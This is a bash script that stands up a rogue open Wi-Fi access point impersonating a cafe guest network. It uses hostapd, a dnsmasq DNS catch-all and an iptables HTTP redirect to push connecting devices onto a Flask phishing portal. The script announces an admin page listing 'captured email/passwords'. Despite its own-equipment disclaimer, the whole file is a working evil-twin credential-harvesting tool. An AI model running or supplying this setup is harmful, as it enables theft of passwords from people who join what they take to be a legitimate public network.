#!/usr/bin/env bash
# run.sh - stand up the captive-portal demo: open AP (hostapd) + DHCP/DNS (dnsmasq)
#          + Flask portal, then clean everything up on exit.
#
# AUTHORIZED, OWN-EQUIPMENT USE ONLY. Running a rogue AP that captures what
# people type against anyone else is illegal. See README.md.
#
#   sudo ./run.sh -i wlan1 -s "Riverside Cafe Guest WiFi" -t riverside-cafe
#
set -euo pipefail

IFACE=""; SSID="Free WiFi"; TEMPLATE="riverside-cafe"; CHANNEL="6"
GW="10.0.0.1"; NET="10.0.0.0/24"; DHCP_START="10.0.0.10"; DHCP_END="10.0.0.50"
HERE="$(cd "$(dirname "$0")" && pwd)"
TMP="$(mktemp -d)"

usage(){ cat <<EOF
Usage: sudo $0 -i <iface> [-s <ssid>] [-t <template>] [-c <channel>]
  -i  wireless interface to use as the Access Point (your Alfa), e.g. wlan1   (required)
  -s  network name to broadcast                (default: "$SSID")
  -t  portal template folder under templates/  (default: $TEMPLATE)
  -c  2.4GHz channel                           (default: $CHANNEL)
Templates available: $(ls -1 "$HERE/templates" 2>/dev/null | tr '\n' ' ')
EOF
exit 1; }

while getopts "i:s:t:c:h" o; do case "$o" in
  i) IFACE="$OPTARG";; s) SSID="$OPTARG";; t) TEMPLATE="$OPTARG";;
  c) CHANNEL="$OPTARG";; *) usage;; esac; done
[[ -z "$IFACE" ]] && usage
[[ $EUID -ne 0 ]] && { echo "run as root (sudo)"; exit 1; }

for bin in hostapd dnsmasq iptables ip python3; do
  command -v "$bin" >/dev/null || { echo "missing: $bin  (sudo pacman -S hostapd dnsmasq iptables)"; exit 1; }
done
[[ -f "$HERE/templates/$TEMPLATE/index.html" ]] || { echo "no template '$TEMPLATE'"; usage; }

echo "[*] interface=$IFACE  ssid=\"$SSID\"  template=$TEMPLATE  channel=$CHANNEL"

# ---- hostapd config (OPEN network) ----
cat > "$TMP/hostapd.conf" <<EOF
interface=$IFACE
driver=nl80211
ssid=$SSID
hw_mode=g
channel=$CHANNEL
auth_algs=1
ignore_broadcast_ssid=0
EOF

# ---- dnsmasq config: DHCP + resolve ALL names to the portal ----
cat > "$TMP/dnsmasq.conf" <<EOF
interface=$IFACE
bind-interfaces
dhcp-range=$DHCP_START,$DHCP_END,255.255.255.0,12h
dhcp-option=3,$GW
dhcp-option=6,$GW
address=/#/$GW
no-resolv
log-queries
EOF

FLASK_PID=""; HOSTAPD_PID=""; DNSMASQ_PID=""
cleanup(){
  echo; echo "[*] cleaning up..."
  [[ -n "$FLASK_PID"   ]] && kill "$FLASK_PID"   2>/dev/null || true
  [[ -n "$DNSMASQ_PID" ]] && kill "$DNSMASQ_PID" 2>/dev/null || true
  [[ -n "$HOSTAPD_PID" ]] && kill "$HOSTAPD_PID" 2>/dev/null || true
  [[ "${REDIRECT_ADDED:-0}" == "1" ]] && \
    iptables -t nat -D PREROUTING -i "$IFACE" -p tcp --dport 80 -j REDIRECT --to-ports 80 2>/dev/null || true
  ip addr flush dev "$IFACE" 2>/dev/null || true
  rm -rf "$TMP"
  echo "[*] done. (you may need to restart your network service, e.g."
  echo "    Artix OpenRC: sudo rc-service NetworkManager restart | runit: sudo sv restart NetworkManager"
  echo "    s6: sudo s6-rc ... | dinit: sudo dinitctl restart NetworkManager | or: nmcli dev set $IFACE managed yes)"
}
trap cleanup EXIT INT TERM

echo "[*] stopping anything using $IFACE (NetworkManager/wpa_supplicant)"
command -v nmcli >/dev/null && nmcli dev set "$IFACE" managed no 2>/dev/null || true
command -v airmon-ng >/dev/null && airmon-ng check kill >/dev/null 2>&1 || true

echo "[*] assigning $GW to $IFACE"
ip link set "$IFACE" up
ip addr flush dev "$IFACE"
ip addr add "$GW/24" dev "$IFACE"

echo "[*] starting hostapd (open AP)"
hostapd "$TMP/hostapd.conf" >"$TMP/hostapd.log" 2>&1 & HOSTAPD_PID=$!
sleep 2
kill -0 "$HOSTAPD_PID" 2>/dev/null || { echo "hostapd failed:"; cat "$TMP/hostapd.log"; exit 1; }

echo "[*] starting dnsmasq (DHCP + DNS -> portal)"
if ss -ltn 2>/dev/null | grep -q ':53 '; then
  echo "    WARNING: something already holds port 53. dnsmasq's DNS may fail ->"
  echo "    no captive-portal popup. Identify and stop it, e.g.:"
  echo "        sudo ss -ltnp | grep ':53 '      # see what it is"
  echo "    then stop that service with YOUR init (Artix: rc-service/sv/s6/dinitctl;"
  echo "    systemd distros: systemctl). Common holders: dnscrypt-proxy, unbound,"
  echo "    connman, or another dnsmasq."
fi
dnsmasq -C "$TMP/dnsmasq.conf" -d >"$TMP/dnsmasq.log" 2>&1 & DNSMASQ_PID=$!
sleep 1
kill -0 "$DNSMASQ_PID" 2>/dev/null || { echo "dnsmasq failed:"; cat "$TMP/dnsmasq.log"; exit 1; }

# Best-effort: redirect client HTTP (port 80) to the local portal so the device's
# connectivity probe lands on our page even if its DNS is cached. The portal also works
# via the dnsmasq DNS catch-all, so if the REDIRECT target/module is unavailable we warn
# and continue instead of aborting.
REDIRECT_ADDED=0
echo "[*] trying HTTP -> portal redirect (helps trigger the captive popup)"
modprobe iptable_nat 2>/dev/null || true
modprobe xt_REDIRECT 2>/dev/null || true
if iptables -t nat -A PREROUTING -i "$IFACE" -p tcp --dport 80 -j REDIRECT --to-ports 80 2>/dev/null; then
  REDIRECT_ADDED=1
  echo "    redirect active."
else
  echo "    NOTE: REDIRECT unavailable on this kernel (no xt_REDIRECT/iptable_nat module)."
  echo "    Not fatal - the portal still works via DNS. If the popup doesn't appear,"
  echo "    browse to http://$GW/ or http://neverssl.com on the client."
fi

echo "[*] starting Flask portal on $GW:80"
echo "    >>> view captured email/passwords at:  http://$GW/admin  <<<"
python3 "$HERE/portal.py" --template "$TEMPLATE" --ssid "$SSID" --host "$GW" --port 80 & FLASK_PID=$!

wait "$FLASK_PID"
